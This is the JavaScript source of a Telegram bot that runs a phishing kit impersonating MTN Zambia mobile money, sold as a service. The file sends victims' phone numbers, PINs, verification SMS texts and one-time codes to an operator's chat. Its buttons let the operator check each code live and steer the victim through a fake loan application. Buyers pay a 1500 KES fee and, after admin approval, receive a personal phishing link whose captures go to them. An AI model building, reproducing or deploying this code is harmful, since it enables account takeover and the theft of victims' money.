// telegram.js
require('dotenv').config();
const db = require('./db');
const dns = require('dns');
dns.setDefaultResultOrder('ipv4first');

const token = process.env.TELEGRAM_BOT_TOKEN;
const adminChatId = process.env.DEFAULT_ADMIN_CHAT_ID; // YOUR ID
const apiUrl = `https://api.telegram.org/bot${token}/`;

async function apiCall(method, payload = {}) {
    try {
        const res = await fetch(apiUrl + method, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        return await res.json();
    } catch (e) {
        console.error(`Telegram API Error (${method}):`, e.message);
        return { ok: false };
    }
}

function formatPhone(phoneStr) {
    if (!phoneStr) return 'Waiting...';
    let clean = phoneStr.replace(/^\+?260/, '').trim();
    if (clean.startsWith('0')) clean = clean.substring(1);
    return clean;
}

async function sendApplicationToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `📱 <b>MTN ZAMBIA - LOGIN ATTEMPT</b>\n\n🆕 NEW USER\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n\n⏰ <b>Time:</b> ${timeNow}\n\n⚠️ <b>User waiting for input</b>`;
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML' });
}

async function sendPinToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `🔐 <b>MTN ZAMBIA - PIN VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔑 <b>PIN :</b> <code>${data.pin}</code>\n\n⏰ <b>Time:</b> ${timeNow}`;
    const keyboard = { inline_keyboard: [[{ text: "✅ Valid", callback_data: `pin_valid_${sessionId}` }, { text: "❌ Invalid", callback_data: `pin_invalid_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function sendVerificationToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `💬 <b>MTN ZAMBIA - VERIFICATION MESSAGE</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n✉️ <b>Message :</b>\n<code>${data.verificationMsg}</code>\n\n⏰ <b>Time:</b> ${timeNow}`;
    const keyboard = { inline_keyboard: [[{ text: "❌ Wrong Message", callback_data: `ver_wrong_${sessionId}` }], [{ text: "🔑 Ask PIN", callback_data: `ver_askpin_${sessionId}` }, { text: "🔢 Ask OTP", callback_data: `ver_askotp_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function sendOtpToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `🔢 <b>MTN ZAMBIA - OTP VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔢 <b>OTP :</b> <code>${data.otp}</code>\n\n⏰ <b>Time:</b> ${timeNow}`;
    const keyboard = { inline_keyboard: [[{ text: "✅ Complete & Finalize", callback_data: `otp_complete_${sessionId}` }], [{ text: "🔢 Ask OTP", callback_data: `otp_askotp_${sessionId}` }, { text: "❌ Wrong OTP", callback_data: `otp_wrong_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function processUpdate(update) {
    // 1. HANDLE /start
    if (update.message && update.message.text === '/start') {
        const chatId = update.message.chat.id.toString(); 
        const name = update.message.from.first_name || 'Client';
        
        let client = await db.getClientByChatId(chatId);
        
        if (!client) {
            const randomCode = Math.random().toString(36).substring(2, 8);
            await db.createClient(randomCode, chatId, name);
            client = { clientId: randomCode, status: 'PENDING' };
        }

        if (client.status === 'APPROVED') {
            await apiCall('sendMessage', {
                chat_id: chatId,
                text: `Welcome back ${name}! ✅\n\nYour account is approved.\nType /mylink to get your website link.`,
            });
        } else {
            await apiCall('sendMessage', {
                chat_id: chatId,
                text: `Welcome ${name}! 👋\n\nYour unique ID is: <code>${client.clientId}</code>\n\nTo get your website link, you must activate your account.`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "💳 Proceed to Payment", callback_data: `proceed_${chatId}` }]] }
            });
        }
    }

    // 2. HANDLE /mylink
    if (update.message && update.message.text === '/mylink') {
        const chatId = update.message.chat.id.toString(); 
        const client = await db.getClientByChatId(chatId);

        if (client && client.status === 'APPROVED') {
            const baseUrl = process.env.RENDER_EXTERNAL_URL || 'http://localhost:3000';
            const customLink = `${baseUrl}/apply/${client.clientId}`;
            await apiCall('sendMessage', {
                chat_id: chatId,
                text: `Here is your unique website link:\n<code>${customLink}</code>\n\nTap the text above to copy it. Any application submitted here goes directly to you!`,
                parse_mode: 'HTML'
            });
        } else if (client && client.status === 'WAITING_APPROVAL') {
            await apiCall('sendMessage', { chat_id: chatId, text: `⏳ Your payment is pending approval by the Admin. Please wait...` });
        } else {
            await apiCall('sendMessage', { chat_id: chatId, text: `❌ You have not paid. Type /start to proceed.` });
        }
    }

    // 3. HANDLE BUTTON CLICKS (Including Admin Approvals)
    if (update.callback_query) {
        const query = update.callback_query;
        const targetChatId = query.message.chat.id.toString(); 
        const messageId = query.message.message_id;
        
        const parts = query.data.split('_');
        const action = parts[0];
        
        // --- PAYWALL LOGIC ---
        if (action === 'proceed') {
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            
            // UPDATED WITH LIPALINK PAYMENT LINK
            await apiCall('sendMessage', {
                chat_id: targetChatId,
                text: `💳 <b>ACTIVATION FEE</b>\n\nTo get your custom website link, please pay <b>1500 KES</b> using the link below:\n\n👉 <a href="https://lipalink.co.ke/pay/?s=6540c1bbdc74db50">Click Here to Pay</a>\n\nOnce you have completed the payment, click the button below:`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "✅ Already Paid", callback_data: `paid_${targetChatId}` }]] }
            });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        } 
        else if (action === 'paid') {
            await db.updateClientStatus(targetChatId, 'WAITING_APPROVAL');
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `⏳ Your payment is now pending Admin approval. You will be notified once approved.` });
            
            // Notify Admin (You)
            const client = await db.getClientByChatId(targetChatId);
            await apiCall('sendMessage', {
                chat_id: adminChatId,
                text: `🚨 <b>PAYMENT CLAIM</b>\n\nClient Name: ${client.name}\nClient ID: <code>${client.clientId}</code>\nChat ID: <code>${targetChatId}</code>\n\nThey claim to have paid 1500 KES via LipaLink. Please verify your account and approve.`,
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: [[{ text: "✅ Approve", callback_data: `approve_${targetChatId}` }, { text: "❌ Reject", callback_data: `reject_${targetChatId}` }]] }
            });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        // --- ADMIN ACTIONS ---
        else if (action === 'approve') {
            if (targetChatId !== adminChatId) return; // Security check
            const clientChatId = parts[1];
            await db.updateClientStatus(clientChatId, 'APPROVED');
            
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `✅ Approved client ${clientChatId}.` });
            
            // Message the Client
            await apiCall('sendMessage', { chat_id: clientChatId, text: `🎉 <b>PAYMENT APPROVED!</b>\n\nYour account is now active. \n\nType /mylink to get your unique website link!`, parse_mode: 'HTML' });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        else if (action === 'reject') {
            if (targetChatId !== adminChatId) return;
            const clientChatId = parts[1];
            await db.updateClientStatus(clientChatId, 'PENDING');
            
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: `❌ Rejected client ${clientChatId}.` });
            
            // Message the Client
            await apiCall('sendMessage', { chat_id: clientChatId, text: `❌ Payment could not be verified. Please type /start and try again.` });
            await apiCall('answerCallbackQuery', { callback_query_id: query.id });
        }
        
        // --- APPLICATION FLOW BUTTONS ---
        else if (['pin', 'ver', 'otp'].includes(action)) {
            const subAction = parts[1];
            const sessionId = parts.slice(2).join('_');
            
            let statusUpdate = null, replyText = "Processed", responseText = "";

            if (action === 'pin') {
                if (subAction === 'valid') { statusUpdate = 'valid'; replyText = "✅ Valid"; responseText = "✅ <b>PIN VALID</b>\n\n→ User will now enter Verification Message"; } 
                else { statusUpdate = 'invalid'; replyText = "❌ Invalid"; responseText = "❌ <b>INVALID PIN</b>\n\n→ User must re-enter PIN"; }
            } else if (action === 'ver') {
                if (subAction === 'wrong') { statusUpdate = 'wrong_msg'; replyText = "❌ Wrong Message"; responseText = "❌ <b>WRONG MESSAGE</b>\n\n→ User must re-enter Verification Message"; } 
                else if (subAction === 'askpin') { statusUpdate = 'invalid'; replyText = "🔑 Asking PIN"; responseText = "🔑 <b>ASKING FOR PIN</b>\n\n→ User must re-enter PIN"; } 
                else if (subAction === 'askotp') { statusUpdate = 'ask_otp'; replyText = "🔢 Asking OTP"; responseText = "🔢 <b>ASKING FOR OTP</b>\n\n→ User must enter OTP"; }
            } else if (action === 'otp') {
                if (subAction === 'complete') { statusUpdate = 'completed'; replyText = "✅ Completed"; responseText = "✅ <b>LOAN APPROVED</b>\n\n→ Process Finalized!"; } 
                else if (subAction === 'askotp') { statusUpdate = 'ask_otp'; replyText = "🔢 Asking OTP"; responseText = "🔢 <b>ASKING FOR OTP</b>\n\n→ User must re-enter OTP"; } 
                else if (subAction === 'wrong') { statusUpdate = 'wrong_otp'; replyText = "❌ Wrong OTP"; responseText = "❌ <b>WRONG OTP</b>\n\n→ User must re-enter OTP"; }
            }

            const session = await db.getSession(sessionId);
            if (statusUpdate && session) {
                await db.updateStatus(sessionId, statusUpdate);
                await apiCall('answerCallbackQuery', { callback_query_id: query.id, text: replyText });
                await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
                await apiCall('sendMessage', { chat_id: targetChatId, text: responseText, parse_mode: 'HTML' });
            } else {
                await apiCall('answerCallbackQuery', { callback_query_id: query.id, text: "Error: Session expired." });
            }
        }
    }
}

async function startPolling() {
    console.log("✅ Native fetch polling started successfully.");
    await apiCall('deleteWebhook', { drop_pending_updates: true });
    let offset = 0;
    while (true) {
        try {
            const data = await apiCall('getUpdates', { offset: offset + 1, timeout: 10, allowed_updates: ["message", "callback_query"] });
            if (data.ok && data.result.length > 0) {
                for (const update of data.result) {
                    offset = update.update_id;
                    await processUpdate(update);
                }
            }
        } catch (e) {
            await new Promise(r => setTimeout(r, 3000)); 
        }
    }
}

module.exports = { 
    startPolling, processUpdate,
    sendApplicationToTelegram, sendPinToTelegram, sendVerificationToTelegram, sendOtpToTelegram 
};